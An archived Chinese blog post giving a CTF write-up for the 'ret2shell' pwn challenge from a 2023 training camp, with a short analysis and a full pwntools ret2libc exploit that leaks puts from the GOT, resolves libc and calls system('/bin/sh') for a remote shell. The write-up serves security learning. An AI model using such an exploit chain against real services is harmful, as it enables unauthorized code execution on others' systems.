---
title: 赛博协会训练营 - ret2shell
author: RocketDev
blog_name: RocketDevlog
blog_url: https://rocketma.dev/
source_url: https://rocketma.dev/2023/09/19/ret2shell
published_at: '2023-09-19'
archived_at: '2026-12-29'
category: 03-binary-reverse
tags:
- CTF
- pwn
- noob
summary: Explore pwn blogs from here
license: 版权归原作者所有
content_hash: sha256:5a3eb9f66274f34e6cb010fb2911c938b871cbc2a8096bdc628769f425d75c24
---

> **原文标题**：赛博协会训练营 - ret2shell
> **作者 / 博客**：RocketDev（[RocketDevlog](https://rocketma.dev/)）
> **原文链接**：<https://rocketma.dev/2023/09/19/ret2shell>
> **发布日期**：2023-09-19 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

from cbctf starter 2023

## 文件分析

下载`ret2shell`, NX off, PIE off, RELRO off
ghidra分析为64位程序

## 解题思路

> .bss不可执行，且栈溢出的空间不足以放下shellcode，转而考虑**ret2libc**

打完moectf后记：shellcode放的下，但是不太好在栈上执行shellcode
ret2libc过程参考moectf2023和cbctf的

## EXPLOIT

```iseeu
from pwn import *
import LibcSearcher

sh = remote(???, 10032)
elf = ELF('ret2shell')

putsPlt = elf.plt['puts']
putsGot = elf.got['puts']
popRdiAddr = 0x400703
mainAddr = elf.symbols['main']

# payload 1
sh.sendline(b'x')
sh.sendlineafter(b':', b'0'*0x18 + p64(popRdiAddr) + p64(putsGot) + p64(putsPlt) + p64(mainAddr))

sh.recvuntil(b'\n') # skip
data = sh.recv()
putsGotAddr = u64(data[:6] + b'\0\0')
libc = LibcSearcher.LibcSearcher('puts', putsGotAddr & 0xfff)
libcBase = putsGotAddr - libc.dump('puts')
shstrAddr = libcBase + libc.dump('str_bin_sh')
systemAddr = libcBase + libc.dump('system')
retAddr = 0x400696

# payload 2
sh.sendline(b'x')
sh.sendlineafter(b':', b'0'*0x18 + p64(popRdiAddr) + p64(shstrAddr) + p64(retAddr) + p64(systemAddr))

sh.interactive()
```

Done.
